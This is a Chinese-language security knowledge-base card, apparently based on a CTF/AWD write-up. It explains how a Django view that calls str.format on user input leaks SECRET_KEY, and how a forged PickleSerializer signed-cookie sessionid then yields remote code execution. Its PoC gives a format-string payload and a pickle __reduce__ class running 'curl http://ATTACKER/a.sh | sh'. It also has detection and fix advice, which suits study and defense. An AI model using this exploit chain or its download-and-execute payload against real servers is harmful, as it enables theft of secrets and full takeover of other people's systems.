---
id: web-python-deserialization-django-format-injection-secret-key-pickle-session-rce
title: Django 视图 str.format 注入泄露 SECRET_KEY：format 属性链读 settings，再伪造 signed_cookies PickleSerializer sessionid 反序列化 RCE
type: scenario
domain: web
path: web/python/deserialization
technique: django-format-string-injection-secret-key-pickle-session-rce
tags:
- python
- django
- format-string
- str-format
- secret-key
- pickle
- session
- signed-cookie
- deserialization
- rce
cve: []
severity: critical
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: verifier-V1294
  verified_at: '2026-12-15T06:37:52+08:00'
  notes: 已对照原文及8张图核对：views.py Hello() 中 template+request.GET['input'] 再 .format(user=request.user) 的 format 注入入口与图08一致；PickleSerializer+signing.dumps(salt=django.contrib.sessions.backends.signed_cookies) 伪造 sessionid 的 PoC 与原文脚本一致。原文未给出 format 读 SECRET_KEY 的具体 payload、未写 Django 版本，卡内已注明属性链为典型构造。未实际复现。
url: /docs/web/python/deserialization/web-python-deserialization-django-format-injection-secret-key-pickle-session-rce/
draft: false
kb_aliases:
- Django str.format 注入
- Django 格式化字符串注入
- template.format(user=request.user) 注入
- Django SECRET_KEY 代码执行
- signed_cookies sessionid 伪造
- PickleSerializer session RCE
---

## 一句话结论

Django 视图把 `request.GET['input']` 拼进 `'Hello {user}, ...'` 字符串后调用 `.format(user=request.user)` 时，输入里的 `{...}` 字段表达式会在 format 阶段被求值，可用属性链（如 `{user.__class__.__init__.__globals__[settings].SECRET_KEY}`）读出 settings.SECRET_KEY；拿到 SECRET_KEY 后，若站点 SESSION_ENGINE 为 signed_cookies、SESSION_SERIALIZER 为 PickleSerializer，用 `signing.dumps(恶意对象, key=SECRET_KEY, serializer=PickleSerializer, salt='django.contrib.sessions.backends.signed_cookies')` 伪造 `sessionid` cookie，服务端反序列化时经 `__reduce__` 执行 `os.system` 命令，形成 RCE。

## 原理

- **入口**：视图 `Hello(request)` 写成 `template = 'Hello {user}, This is your input: ' + request.GET['input']; return HttpResponse(template.format(user=request.user))`。Python `str.format` 字段名支持属性访问与下标访问，而模板串尾部的用户输入会被当作格式串的一部分解析，等于把「任意对象属性链求值」交给攻击者。
- **为什么能到 settings**：`user.__class__.__init__.__globals__` 取到类构造函数所在模块的全局命名空间（Django 模型初始化函数定义于 `django/db/models/base.py`，模块顶部 `from django.conf import settings` 导入过 settings），再经下标 `[settings]` 取到 settings 对象并读 `.SECRET_KEY`；`str.format` 不像模板引擎那样封锁下划线属性，也不转义花括号。
- **拿到 SECRET_KEY 之后**：Django `signed_cookies` session 后端把整个 session 经 SECRET_KEY 签名后放在 cookie 里；若序列化器为 PickleSerializer，服务端验签后直接 `pickle.loads`。知道 SECRET_KEY 即可用 `django.core.signing.dumps(obj, key=SECRET_KEY, serializer=PickleSerializer, salt='django.contrib.sessions.backends.signed_cookies')` 生成合法签名的任意 pickle 对象作为 `sessionid` 值。
- **pickle RCE**：自定义类 `__reduce__` 返回 `(os.system, (command,))`，`pickle.loads` 时即调用 `os.system(command)`；payload 经 `signing.dumps`（内部 TimestampSigner + base64）签名后放进 `Cookie: sessionid=...` 发出，服务端处理任意请求加载 session 时即触发。
- **同构环境**：在 AWD/多队伍同镜像场景下各队 SECRET_KEY 相同，一份伪造 cookie 可批量重放所有队伍（本环境即从格式化漏洞看到各队 SECRET_KEY 一致）。

## 触发条件

- Django 视图把用户可控输入拼进随后调用 `.format(...)` 的字符串（如 `'...' + request.GET['input']` 再 `.format(user=request.user)`）。
- 目标 SESSION_ENGINE 为 `django.contrib.sessions.backends.signed_cookies` 且 SESSION_SERIALIZER 为 PickleSerializer（旧版 Django 默认或显式配置）。
- 能从 format 注入点经属性链读到 settings.SECRET_KEY（属性链随 Django/Python 版本调整）。
- 能发送带自定义 Cookie 的 HTTP 请求。

## 利用步骤

1. 读 views.py，找到 `template.format(user=request.user)` 且 `input` 取自 `request.GET['input']` 的 Hello 视图。
2. 构造 format payload 读密钥，如 `?input={user.__class__.__init__.__globals__[settings].SECRET_KEY}`（原文未给出具体 payload，作者称经该格式化漏洞查看 SECRET_KEY；属性链按目标版本调整），从响应取 SECRET_KEY。
3. 用 SECRET_KEY 构造恶意 pickle 会话：`class Run: def __reduce__(self): return (os.system, (command,))`；`signing.dumps(Run(), key=SECRET_KEY, serializer=PickleSerializer, salt='django.contrib.sessions.backends.signed_cookies')`。
4. 发送 `Cookie: sessionid=<sess>` 的请求（任意页面），服务端加载 session 触发 `os.system`。
5. 命令回显在服务器侧（攻击者不可见）：用 `curl http://<攻击机>/a.sh | sh` 之类带外脚本或写文件再读；原文作者因自写回传脚本有 bug 未拿到 flag，但 RCE 已发生。
6. 同构多靶机：SECRET_KEY 相同时同一 cookie 批量重放（见关联卡）。

## PoC

```python
# 伪造 signed_cookies PickleSerializer sessionid（原文所用思路的核心）
import os
from django.contrib.sessions.serializers import PickleSerializer
from django.core import signing

class Run(object):
    def __reduce__(self):
        return (os.system, ('curl http://ATTACKER/a.sh | sh',))

sess = signing.dumps(Run(),
                     key=SECRET_KEY,
                     serializer=PickleSerializer,
                     salt='django.contrib.sessions.backends.signed_cookies')
print('sessionid={0}'.format(sess))
```

```text
# format 注入读 SECRET_KEY（原文未给出具体 payload；字段表达式按 Django 版本调整）
GET /?input={user.__class__.__init__.__globals__[settings].SECRET_KEY} HTTP/1.1
Host: target
```

```http
GET / HTTP/1.1
Host: target
Cookie: sessionid=<signing.dumps 输出>
```

## 变体与关联

- 同 sink 既有卡：[[web-python-deserialization-django-signed-cookies-pickle-serializer-getattr]]（Django 模板 SSTI 泄露 SECRET_KEY + RestrictedUnpickler 用 builtins.getattr 绕过黑名单手写 pickle opcode）；本卡入口是 str.format 注入而非模板，且环境无 RestrictedUnpickler 沙盒、直接 `__reduce__` os.system，触发条件与 PoC 不同。
- SECRET_KEY 泄露的其它路径：[[web-python-ssti-django-model-meta-settings-secret-key-leak]]（模板 SSTI 公共属性链）、[[web-python-framework-django-signed-cookies-session-forge-auth-user-hash]]（用 SECRET_KEY 伪造 auth session 冒充 admin）。
- str.format 注入其它变体：[[web-python-ssti-str-format-double-format-dict-leak-flask-secret]]（二次 format 泄露字典 → Flask secret）。
- 同构多靶机批量重放：[[ctf-web-awd-shared-secret-batch-replay]]。
- 边界：SESSION_SERIALIZER 为 JSON、SECRET_KEY 未知或无法经 format 链到达、或 format 注入被过滤时，本链不成立。

## 检测与防御

- 检测：请求参数出现 `{...__class__...__globals__...}` 等 format 字段表达式（含 `__globals__`、`settings`、`SECRET_KEY` 字样）；异常 `sessionid` cookie（pickle/base64 特征而非 JSON）；python 进程派生子进程（os.system/curl）。
- 防御：不要对拼接了用户输入的字符串调用 `.format()`（改为模板变量渲染或先转义）；SECRET_KEY 保密并定期轮换；不要用 PickleSerializer 作 session 序列化器（用 JSON）；升级 Django（旧版默认 PickleSerializer 属已知危险项）。
- 修复：`template.format(user=request.user)` 改为固定格式串 + 用户输入当数据，不让输入进入格式串。
